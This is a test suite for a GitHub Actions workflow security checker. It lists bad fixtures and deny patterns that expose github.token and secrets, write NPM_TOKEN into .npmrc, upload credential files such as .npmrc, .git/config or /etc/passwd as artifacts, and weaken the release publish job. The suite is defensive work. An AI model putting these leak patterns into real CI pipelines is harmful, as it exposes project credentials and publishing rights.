  ['github.token under another variable name', 'token', 'ci.yml', ci(TITLE, 'DOGWOOD_T: ${{ github.token }}')],
  ['github.token inside a larger value', 'token', 'ci.yml', ci(TITLE, 'GH_TOKEN: x${{ github.token }}')],
  ['github.token as an action input', 'token', 'ci.yml', ci('          persist-credentials: false\n', '          persist-credentials: false\n          fetch-depth: ${{ github.token }}\n')],
  ['github.token in a job name', 'token', 'ci.yml', ci('    name: Test (Node ${{ matrix.node }})', '    name: Test ${{ github.token }}')],
  ['github.token in an env of a uses step', 'token', 'ci.yml', ci(`      - name: Check out\n        ${CHECKOUT}\n`, `      - name: Check out\n        env:\n          GH_TOKEN: \${{ github.token }}\n        ${CHECKOUT}\n`)],

  // No secrets, no npm token.
  ['a secret reference', 'secrets', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ secrets.DEPLOY_KEY }}')],
  ['an indexed secret reference', 'secrets', 'ci.yml', ci(TITLE, "DOGWOOD_TITLE: ${{ secrets['DEPLOY_KEY'] }}")],
  ['secrets.GITHUB_TOKEN', 'secrets', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ secrets.GITHUB_TOKEN }}')],
  ['the secrets context in another case', 'secrets', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ Secrets.DEPLOY_KEY }}')],
  ['the secrets context in upper case, indexed', 'secrets', 'ci.yml', ci(TITLE, "DOGWOOD_TITLE: ${{ SECRETS['ANYTHING'] }}")],
  ['the secrets context with spaces before the dot', 'secrets', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ secrets . X }}')],
  ['secrets: inherit', 'secrets', 'ci.yml', ci('    timeout-minutes: 10', '    timeout-minutes: 10\n    secrets: inherit')],
  ['Secrets: inherit', 'secrets', 'ci.yml', ci('    timeout-minutes: 10', '    timeout-minutes: 10\n    Secrets: inherit')],
  ['NODE_AUTH_TOKEN', 'secrets', 'ci.yml', ci(TITLE, 'NODE_AUTH_TOKEN: x')],
  ['npm_config_registry', 'secrets', 'ci.yml', ci(TITLE, 'npm_config_registry: https://example.com/')],
  ['NPM_TOKEN in a script', 'secrets', 'ci.yml', ci(RUN, '          echo "//registry.npmjs.org/:_authToken=$NPM_TOKEN" > .npmrc\n')],

  // Artifacts: literal paths.
  ...['.', './', '${{ github.workspace }}', "'**'", "'./**/*'", "'?*'", "'[a-zA-Z0-9]*'", "'*'", "'*.*'", 'reports/**', "'reports/*'", "'{src,.git}/**'", '.npmrc', 'config/npmrc', '/home/runner/work',
    '../', '.git/config', 'reports/../.git/config', '~/report.txt', '$HOME/report.txt', "'!reports/x'", 'reports/.hidden', "'rep*/summary.txt'",
  ].map((path) => [`uploading ${path}`, 'artifact-path', 'ci.yml', ci('path: reports/summary.txt', `path: ${path}`)]),
  ['uploading .npmrc among other paths', 'artifact-path', 'ci.yml', ci('path: reports/summary.txt', 'path: |\n            reports/summary.txt\n            ~/.npmrc')],
  ['uploading with no path', 'artifact-path', 'ci.yml', ci('          path: reports/summary.txt\n', '')],
  ['including hidden files', 'action-inputs', 'ci.yml', ci('path: reports/summary.txt', 'path: reports/summary.txt\n          include-hidden-files: true')],
  ['including hidden files, in another case', 'action-inputs', 'ci.yml', ci('path: reports/summary.txt', 'path: reports/summary.txt\n          Include-Hidden-Files: true')],

  // Caches.
  ['actions/cache', 'cache', 'ci.yml', `${CI}      - uses: actions/cache@${SHA} # v5.0.0\n        with:\n          path: node_modules\n          key: x\n`],
  ['actions/Cache', 'cache', 'ci.yml', `${CI}      - uses: actions/Cache@${SHA} # v5.0.0\n        with:\n          path: node_modules\n          key: x\n`],
  ['actions/cache/restore in the release', 'cache', 'release.yml', release('      - name: Install dev dependencies from the lockfile, without lifecycle scripts\n        run: npm ci --ignore-scripts\n\n      - name: Check workflow invariants', `      - uses: actions/cache/restore@${SHA} # v5.0.0\n        with:\n          path: node_modules\n          key: x\n\n      - name: Check workflow invariants`)],
  ['setup-node cache: npm', 'cache', 'ci.yml', ci('          package-manager-cache: false', '          package-manager-cache: false\n          cache: npm')],
  ['setup-node Cache: npm', 'action-inputs', 'ci.yml', ci('          package-manager-cache: false', '          package-manager-cache: false\n          Cache: npm')],
  ['CodeQL TRAP caching left at its default (on)', 'cache', 'codeql.yml', swap(CODEQL, '          trap-caching: false\n', '')],
  ['CodeQL TRAP caching switched on', 'cache', 'codeql.yml', swap(CODEQL, 'trap-caching: false', 'trap-caching: true')],
  ['setup-node with automatic caching left on', 'cache', 'ci.yml', ci('          package-manager-cache: false\n', '')],
  ['CodeQL dependency caching', 'cache', 'codeql.yml', swap(CODEQL, 'dependency-caching: false', 'dependency-caching: true')],

  // The release workflow: the whole file equals the committed shape.
  ['a publish job in another environment', 'release-shape', 'release.yml', release('    environment: npm-publish', '    environment: staging')],
  ['a publish job without the environment', 'release-shape', 'release.yml', release('    environment: npm-publish\n', '')],
  ['a publish job that does not wait for the rebuild', 'release-shape', 'release.yml', release('    needs:\n      - build\n      - rebuild\n', '    needs:\n      - build\n')],
  ['a publish job with contents: write', 'release-shape', 'release.yml', release('      id-token: write # the OIDC', '      contents: write\n      id-token: write # the OIDC')],
  ['a publish job without declared permissions', 'release-shape', 'release.yml', release('    permissions:\n      id-token: write # the OIDC token that npm trusted publishing exchanges and that signs provenance\n', '')],
  ['a publish job with a condition', 'release-shape', 'release.yml', release('    environment: npm-publish\n', '    environment: npm-publish\n    if: always()\n')],
  ['a publish job that checks out the repository', 'release-shape', 'release.yml', release(PUBLISH_SETUP, `      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: false\n\n${PUBLISH_SETUP}`)],
  ['a publish job that runs npm ci', 'release-shape', 'release.yml', release(`          ${STAGE}\n`, `          npm ci --ignore-scripts\n          ${STAGE}\n`)],
  ['a publish job that publishes directly', 'release-shape', 'release.yml', release(STAGE, STAGE.replace('npm stage publish', 'npm publish'))],
  ['a publish job that stages the directory, with lifecycle scripts', 'release-shape', 'release.yml', release(STAGE, 'npm stage publish --provenance --access public')],
  ['one changed character in a publish script', 'release-shape', 'release.yml', release('[ "$BUILD_SHA256" = "$REBUILD_SHA256" ] \\', '[ "$BUILD_SHA256" != "$REBUILD_SHA256" ] \\')],
  ['a comment added to a publish script', 'release-shape', 'release.yml', release(`          ${STAGE}\n`, `          # harmless\n          ${STAGE}\n`)],
  ['an added step in the publish job', 'release-shape', 'release.yml', `${RELEASE}      - run: echo done\n`],
  ['another environment variable for a publish step', 'release-shape', 'release.yml', release('          REBUILD_SHA256: ${{ needs.rebuild.outputs.sha256 }}\n', '          REBUILD_SHA256: ${{ needs.rebuild.outputs.sha256 }}\n          DOGWOOD_X: y\n')],
  ['the rebuild digest taken from the build job', 'release-shape', 'release.yml', release('REBUILD_SHA256: ${{ needs.rebuild.outputs.sha256 }}', 'REBUILD_SHA256: ${{ needs.build.outputs.sha256 }}')],
  ['another Node in the publish job', 'release-shape', 'release.yml', release(PUBLISH_SETUP, PUBLISH_SETUP.replace('24.24.0', '22.0.0'))],
  ['another commit of setup-node in the publish job', 'release-shape', 'release.yml', release(PUBLISH_SETUP, PUBLISH_SETUP.replace('8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce', SHA))],
  ['another version comment in the publish job', 'release-shape', 'release.yml', release(PUBLISH_SETUP, PUBLISH_SETUP.replace('v7.2.0', 'v7.2.1'))],
  ['the publish job downloading another artifact', 'release-shape', 'release.yml', release('          name: npm-tarball\n          path: release-artifact\n', '          name: other\n          path: release-artifact\n')],
  ['publish steps in another order', 'release-shape', 'release.yml', release(PUBLISH_SETUP, '      - name: Download the tarball this run built\n').replace('          path: release-artifact\n\n      - name: Verify the toolchain, the two builds', `          path: release-artifact\n\n${PUBLISH_SETUP.replace('      - name: Download the tarball this run built\n', '')}      - name: Verify the toolchain, the two builds`)],
  ['a longer timeout for the publish job', 'release-shape', 'release.yml', release('    timeout-minutes: 10\n    environment', '    timeout-minutes: 300\n    environment')],
  ['a release with no publish job', 'release-shape', 'release.yml', RELEASE.slice(0, PUBLISH_AT)],
  ['a release with no rebuild job', 'release-shape', 'release.yml', RELEASE.slice(0, RELEASE.indexOf('  # The same tarball again')) + RELEASE.slice(PUBLISH_AT)],
  ['a build job that skips the tag verification', 'release-shape', 'release.yml', release('        run: node scripts/release-verify.mjs tag\n\n      - name: Install dev dependencies from the lockfile, without lifecycle scripts\n        run: npm ci --ignore-scripts\n\n      - name: Check workflow', '        run: node scripts/release-verify.mjs preflight\n\n      - name: Install dev dependencies from the lockfile, without lifecycle scripts\n        run: npm ci --ignore-scripts\n\n      - name: Check workflow')],
  ['a build job with other expected versions', 'release-shape', 'release.yml', release('          EXPECTED_NODE: v22.0.0\n', '          EXPECTED_NODE: v22.1.0\n')],
  ['a build job that uploads something else', 'release-shape', 'release.yml', release('          path: release-artifact/*.tgz\n', '          path: other/*.tgz\n')],
  ['a build job with a shallow checkout', 'release-shape', 'release.yml', RELEASE.replace('          fetch-depth: 0\n', '          fetch-depth: 1\n')],
  ['a release with another reference commit', 'release-shape', 'release.yml', release('  DOGWOOD_SHA: 51a1647ba86f7d6235d7ec6a8dc417de015abbb6', `  DOGWOOD_SHA: ${SHA}`)],
  ['a release that cancels a run in progress', 'release-shape', 'release.yml', release('  cancel-in-progress: false', '  cancel-in-progress: true')],
  ['a release job with an extra key', 'release-shape', 'release.yml', release('    timeout-minutes: 15\n', '    timeout-minutes: 15\n    if: always()\n')],
];

test('the good fixture has no findings', () => {
  assert.deepEqual(checkWorkflow('ci.yml', CI), []);
});

for (const [what, rule, file, text] of BAD) {
  test(`${rule}: ${what}`, () => {
    const fired = rules(file, text);
    assert.ok(fired.includes(rule), `expected ${rule}, got [${fired.join(', ')}]`);
  });
}

test('the BAD fixtures differ from the good ones', () => {
  for (const [what, , , text] of BAD) assert.ok(![CI, LINT, CODEQL, SCORECARD].includes(text), what);
});

test('a pinned job may move to another commit of an action, and nothing else', () => {
  const bumped = lint('actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: false\n\n      - name: Install zizmor', `actions/checkout@${SHA} # v7.0.2\n        with:\n          persist-credentials: false\n\n      - name: Install zizmor`);
  assert.deepEqual(checkWorkflow('workflow-lint.yml', bumped), []);
  assert.deepEqual(checkWorkflow('workflow-lint.yml', lint('    name: zizmor\n', '    name: Audit with zizmor\n')), []);
  assert.deepEqual(rules('workflow-lint.yml', lint('    timeout-minutes: 5\n    permissions:\n      contents: read # check out the repository\n    steps:\n      - name: Check out\n        uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: false\n\n      - name: Install zizmor', '    timeout-minutes: 6\n    permissions:\n      contents: read # check out the repository\n    steps:\n      - name: Check out\n        uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: false\n\n      - name: Install zizmor')), ['pinned-job']);
});

// ---------------------------------------------------------------------------
// The security review's nineteen bypasses
// ---------------------------------------------------------------------------

test('all nineteen review fixtures are here', () => {
  assert.equal(REVIEW_BYPASSES.length, 19);
  assert.equal(new Set(REVIEW_BYPASSES.map((fixture) => fixture.name)).size, 19);
});

for (const fixture of REVIEW_BYPASSES) {
  test(`review fixture ${fixture.name} fails with ${fixture.rules.join(', ')}`, () => {
    const text = fixture.publishJobOnly ? RELEASE.slice(0, PUBLISH_AT) + fixture.text : fixture.text;
    const fired = rules(fixture.file, text);
    for (const rule of fixture.rules) assert.ok(fired.includes(rule), `expected ${rule}, got [${fired.join(', ')}]`);
    // And under the name the review gave it (x.yml, a file the checker does not know), in a directory of its own.
    const temp = mkdtempSync(join(tmpdir(), 'check-workflows-review-'));
    try {
      const dir = join(temp, '.github', 'workflows');
      mkdirSync(dir, { recursive: true });
      writeFileSync(join(dir, fixture.publishJobOnly ? 'release.yml' : 'x.yml'), text);
      const found = new Set(checkDirectory(dir).findings.map((finding) => finding.rule));
      for (const rule of fixture.rules) assert.ok(found.has(rule), `as a directory: expected ${rule}, got [${[...found].join(', ')}]`);
    } finally {
      rmSync(temp, { recursive: true, force: true });
    }
  });
}

test('the write-scopes fixture is refused scope by scope', () => {
  const fixture = REVIEW_BYPASSES.find((entry) => entry.name === 'bypass-13-write-scopes');
  const scopes = checkWorkflow('ci.yml', fixture.text).filter((finding) => finding.rule === 'job-permissions');
  assert.equal(scopes.length, 11);
});

// ---------------------------------------------------------------------------
// Findings, near-misses and the parts the rules are built from
// ---------------------------------------------------------------------------

test('every finding names its file and a line inside it', () => {
  for (const [, , file, text] of BAD) {
    for (const finding of checkWorkflow(file, text)) {
      assert.equal(finding.file, file);
      assert.ok(Number.isInteger(finding.line) && finding.line >= 1 && finding.line <= text.split('\n').length + 1, `${finding.rule} line ${finding.line}`);
    }
  }
});

test('findings point at the offending line', () => {
  const text = ci('      contents: read # check out', '      contents: read\n      pull-requests: write');
  const finding = checkWorkflow('ci.yml', text).find((f) => f.rule === 'job-permissions');
  assert.equal(text.split('\n')[(finding?.line ?? 0) - 1]?.trim(), 'pull-requests: write');
  const shape = release('    timeout-minutes: 10\n    environment', '    timeout-minutes: 300\n    environment');
  const found = checkWorkflow('release.yml', shape).find((f) => f.rule === 'release-shape');
  assert.equal(shape.split('\n')[(found?.line ?? 0) - 1]?.trim(), 'timeout-minutes: 300');
});

test('things that look similar but are fine stay fine', () => {
  const fine = [
    ci(RUN, '          env FOO=1 node script.js\n'),
    ci(RUN, '          tar -xzf archive.tar.gz && unzip -x file\n'),
    ci(RUN, '          set +x\n'),
    ci(RUN, '          sha256sum --check --strict -\n'),
    ci(RUN, '          git config set user.name x\n'),
    ci(RUN, '          export "$(scripts/pg-test-cluster.sh url)"\n'),
    ci(RUN, '          export FOO=bar\n'),
    ci(RUN, '          npm ci --ignore-scripts --registry https://registry.npmjs.org/\n'),
    ci(RUN, '          npm view x versions --registry=https://registry.npmjs.org/ --json\n'),
    ci(RUN, '          node -e "console.log(process.env.HOME, process.env[\'HOME\'])"\n'),
    ci(RUN, '          echo "$GITHUB_STEP_SUMMARY" "$GITHUB_OUTPUT" "$RUNNER_TEMP"\n'),
    ci('      contents: read # check out', '      contents: read\n      id-token: none'),
    ci('      contents: read # check out', '      contents: none'),
    ci('path: reports/summary.txt', 'path: |\n            reports/summary.txt\n            reports/junit.xml'),
    ci('path: reports/summary.txt', "path: 'release-artifact/*.tgz'"),
    ci('# A workflow that satisfies every rule.', '# Never pull_request_target, never workflow_run, no secrets.X, no self-hosted, no ${{ github.token }}.'),
    ci(TITLE, "DOGWOOD_TITLE: ${{ format('{0} {1}', github.ref, startsWith(github.ref, 'refs/tags/')) }}"),
    ci(TITLE, 'DOGWOOD_DIR: ${{ runner.temp }}/dogwood'),
    ci('        if: ${{ !cancelled() }}\n', '        if: failure()\n'),
    ci('          node-version: ${{ matrix.node }}', `          node-version: ${NODE_PINS[0]}`),
  ];
  for (const text of fine) assert.deepEqual(checkWorkflow('ci.yml', text), [], text);
});

test('names of the workflow, of jobs and of steps are free in release.yml; nothing else is', () => {
  const renamed = RELEASE.replace('name: Release', 'name: Ship').replace('    name: Stage on npm', '    name: Anything').replace('      - name: Download the tarball this run built', '      - name: Fetch');
  assert.notEqual(renamed, RELEASE);
  assert.deepEqual(checkWorkflow('release.yml', renamed), []);
  // A comment is free too; the shape has no comments except the version after `uses:`.
  assert.deepEqual(checkWorkflow('release.yml', release('    environment: npm-publish\n', '    environment: npm-publish # waits for the owner\n')), []);
});

test('the rules for the publish job hold even against a regenerated shape file', () => {
  const cases = [
    release(PUBLISH_SETUP, `      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: false\n\n${PUBLISH_SETUP}`),
    release('    environment: npm-publish', '    environment: staging'),
    release('    needs:\n      - build\n      - rebuild\n', '    needs: build\n'),
    release('      id-token: write # the OIDC', '      contents: read\n      id-token: write # the OIDC'),
    release('    environment: npm-publish\n', '    environment: npm-publish\n    if: always()\n'),
    release('          name: npm-tarball\n          path: release-artifact\n', '          name: npm-tarball\n          path: release-artifact\n          run-id: 1\n'),
  ];
  for (const text of cases) {
    const regenerated = shapeOf(parseYaml(text));
    assert.ok(rules('release.yml', text, { releaseShape: regenerated }).some((rule) => ['release-shape', 'action-inputs', 'job-permissions'].includes(rule)), text.slice(PUBLISH_AT));
  }
  assert.deepEqual(checkWorkflow('release.yml', RELEASE, { releaseShape: shapeOf(parseYaml(RELEASE)) }), []);
});

test('the release shape covers every script, action and value', () => {
  const shape = JSON.stringify(shapeOf(parseYaml(RELEASE)));
  for (const script of scriptHashes(RELEASE)) assert.ok(shape.includes(`sha256:${script.sha256}`), script.step);
  for (const m of RELEASE.matchAll(/uses: (\S+@[0-9a-f]{40}) # (v[0-9.]+)/g)) assert.ok(shape.includes(`${m[1]} # ${m[2]}`), m[1]);
  assert.ok(!shape.includes('Stage on npm'), 'names are left out');
  // Nothing in the release workflow names the package: its name comes from package.json alone.
  const name = JSON.parse(readFileSync(join(dirname(here), 'package.json'), 'utf8')).name;
  assert.ok(!RELEASE.includes(name), `release.yml mentions ${name}`);
});

test('the env-dump lint leaves ordinary commands alone', () => {
  for (const script of ['set -euo pipefail', 'npm ci --ignore-scripts', 'env A=1 B=2 node x.js', 'export A=1', 'export "$(x y)"', 'declare -r A=1', 'tar -xzf a.tgz -C x', 'bash scripts/x.sh -x', 'git config set a b', 'if [ -f x ]; then echo y; fi',
    'shopt -s nullglob dotglob', 'for r in $RESULTS; do echo "$r"; done', 'node -p \'process.env.HOME\'', 'echo "${#files[@]}"']) {
    assert.equal(dumpProblem(script), undefined, script);
  }
});

test('expressions: what is allowed and what is not', () => {
  for (const ok of [' github.ref ', " github.event_name == 'pull_request' ", ' matrix.node ', " join(needs.*.result, ' ') ", ' steps.pack.outputs.sha256 ', ' needs.build.outputs.sha256 ',
    ' runner.temp ', ' always() ', ' !cancelled() && success() ', " contains(github.ref, 'secrets.') ", " fromJSON('[1, 2]')[0] ", ' github.event.pull_request.number || github.ref ', ' true && null ']) {
    assert.deepEqual(inspectExpression(ok).problems, [], ok);
  }
  for (const bad of [' secrets.X ', ' Secrets.X ', ' vars.X ', ' env.X ', ' inputs.x ', ' job.status ', ' strategy.job-index ', ' github ', ' toJSON(github) ', ' toJson(matrix) ', ' TOJSON(needs) ',
    " github['token'] ", ' github.* ', ' github.event.* ', ' GITHUB.token ', ' github.TOKEN ', ' github . Token ', ' runner.debug ', ' runner.* ', " hashFiles('x') ", ' Always() ',
    " matrix['node'] ", " 'unterminated ", ' 0x1F ', " needs.*.outputs['x'] "]) {
    assert.notDeepEqual(inspectExpression(bad).problems, [], bad);
  }
  assert.equal(inspectExpression(' github.token ').token, true);
  assert.equal(inspectExpression(' github . token ').token, true);
  assert.equal(inspectExpression(" format('{0}', github.token) ").token, true);
  assert.equal(inspectExpression(" contains(github.ref, 'github.token') ").token, false);
});

test('artifact paths: what is allowed and what is not', () => {
  for (const ok of ['scorecard.sarif', 'reports/summary.txt', 'release-artifact/*.tgz', 'release-artifact/pkg-*.tgz', 'a/b/c.tar.gz', 'bench/results.json']) assert.equal(artifactPathProblem(ok), undefined, ok);
  for (const bad of ['.', '..', '*', '**', '?*', '*.tgz', 'a/**', 'a/*', 'a/*/b.txt', 'a/b*c*.txt', 'a/[x]*.txt', 'a/{b,c}.txt', '.npmrc', 'a/.npmrc', 'a/npmrc', '.env', '~/x', '/etc/passwd', 'a/../b', '$HOME/x', '${{ github.workspace }}', 'a b', '']) {
    assert.notEqual(artifactPathProblem(bad), undefined, bad);
  }
});

test('the parser reads the subset it claims to', () => {
  const plain = (n) => (n.type === 'map' ? Object.fromEntries(n.entries.map((e) => [e.key, plain(e.value)])) : n.type === 'seq' ? n.items.map(plain) : n.value);
  const doc = plain(parseYaml([
    'a: 1 # one',
    "b: 'it''s'",
    'c: "x # not a comment\\n"',
    'd: [p, \'q, r\', "s"] # list',
    'e: {}',
    'f: []',
    'g:',
    'h:',
    '- 1',
    '- k: v',
    '  l:',
    '    - m',
    'i: |',
    '  line 1',
    '',
    '    line 3 # kept',
    'j: |-',
    '  stripped',
    'k: ${{ a[0] == \'x\' && b || c }}',
    "l: ['${{ x }}', z]",
    'm: a#b',
  ].join('\n')));
  assert.deepEqual(doc, {
    a: '1', b: "it's", c: 'x # not a comment\n', d: ['p', 'q, r', 's'], e: {}, f: [], g: null,
    h: ['1', { k: 'v', l: ['m'] }], i: 'line 1\n\n  line 3 # kept', j: 'stripped',
    k: "${{ a[0] == 'x' && b || c }}", l: ['${{ x }}', 'z'], m: 'a#b',
  });
  const a = parseYaml('a: 1 # one');
  assert.equal(a.type === 'map' && a.entries[0]?.value.type === 'scalar' && a.entries[0].value.comment, 'one');
  for (const bad of ['a: &x 1', 'a: *x', 'a: !!str 1', 'a: {b: 1}', 'a: [1, [2]]', 'a: [${{ x }}]', 'a: [b: c]', '? a\n: b', 'a: 1\n b: 2', 'a:\n\t- 1', 'a: "unterminated', 'a: b: c', '- a\nb: 1',
    'a: |2\n  x', 'a: >\n  x', 'a: >-\n  x', 'a: "\\t"', 'a: "\\u0041"', 'a: 1\nA: 2', 'a:b', 'a : b', '"a": b', 'a: 1\u00a0# x', 'a: 1 # x\u0085b: 2', 'a: 1 # x\u2028b: 2', 'a: b\r\n', '']) {
    assert.throws(() => parseYaml(bad), YamlSubsetError, JSON.stringify(bad));
  }
});

test('every rule the checker can report has a bad fixture here', () => {
  const source = readFileSync(join(here, 'check-workflows.mjs'), 'utf8');
  const defined = new Set([...source.matchAll(/\brule: '([a-z-]+)'|\breport\([^,]+, '([a-z-]+)'/g)].map((m) => m[1] ?? m[2]));
  const covered = new Set([...BAD.map(([, rule]) => rule), 'workflow-files']);
  assert.deepEqual([...defined].sort(), [...covered].sort());
});

test('the directory check refuses stray files, local actions, unknown workflows and an empty directory', () => {
  const temp = mkdtempSync(join(tmpdir(), 'check-workflows-'));
  try {
    const dir = join(temp, '.github', 'workflows');
    mkdirSync(dir, { recursive: true });
    assert.deepEqual(checkDirectory(dir).findings.map((f) => f.rule), ['workflow-files'], 'empty directory');
    assert.deepEqual(checkDirectory(join(temp, 'missing')).findings.map((f) => f.rule), ['workflow-files'], 'missing directory');
    writeFileSync(join(dir, 'ci.yml'), CI);
    writeFileSync(join(dir, 'release.yml'), RELEASE);
    assert.deepEqual(checkDirectory(dir), { files: ['ci.yml', 'release.yml'], findings: [] });
    writeFileSync(join(dir, 'sneaky.yaml'), CI.replace('permissions: {}', 'permissions: write-all'));
    assert.deepEqual(checkDirectory(dir).findings.map((f) => f.rule), ['workflow-files'], 'a .yaml file is not silently skipped');
    rmSync(join(dir, 'sneaky.yaml'));
    // A workflow file the checker has no entry for is a finding even when its content is the good fixture's, and so are its triggers.
    writeFileSync(join(dir, 'extra.yml'), CI);
    assert.deepEqual([...new Set(checkDirectory(dir).findings.map((f) => f.rule))].sort(), ['trigger', 'workflow-files'], 'an unknown workflow file');
    rmSync(join(dir, 'extra.yml'));
    mkdirSync(join(temp, '.github', 'actions', 'setup'), { recursive: true });
    assert.deepEqual(checkDirectory(dir).findings.map((f) => f.rule), ['workflow-files'], 'local actions');
  } finally {
    rmSync(temp, { recursive: true, force: true });
  }
});

test("this repository's workflows have no findings, and every known workflow exists", () => {
  const { files, findings } = checkDirectory(workflows);
  assert.deepEqual(findings, []);
  assert.deepEqual(files, Object.keys(WORKFLOWS).sort());
});

test("this repository's release workflow is the one place with id-token: write, and it only stages", () => {
  const holders = checkDirectory(workflows).files.filter((file) => /^\s*id-token:\s*write\b/im.test(readFileSync(join(workflows, file), 'utf8')));
  assert.deepEqual(holders, ['release.yml']);
  const publish = RELEASE.slice(PUBLISH_AT);
  assert.deepEqual(publish.split('\n').map((line) => line.trim()).filter((line) => line.startsWith('npm ')), [STAGE]);
  assert.ok(!/npm publish/.test(RELEASE.replace(/npm stage publish/g, '')), 'no direct npm publish anywhere in release.yml');
});

test('the policy tables are consistent', () => {
  for (const name of Object.keys(ACTIONS)) assert.equal(name, name.toLowerCase());
  for (const name of ENV_NAMES) assert.match(name, /^[A-Z][A-Z0-9_]*$/);
  // Every pinned job exists, still holds something, and has exactly the committed digest.
  for (const [pin, digest] of Object.entries(PINNED_JOBS)) {
    const [file, job] = pin.split('#');
    assert.match(digest, /^[0-9a-f]{64}$/);
    assert.ok(Object.hasOwn(WORKFLOWS, file ?? ''), pin);
    assert.equal(jobDigest(parseYaml(readFileSync(join(workflows, file ?? ''), 'utf8')), job ?? ''), digest, pin);
  }
  // The exact Node pins are the ones release.yml uses.
  for (const pin of NODE_PINS) assert.ok(RELEASE.includes(`node-version: ${pin}\n`), pin);
});
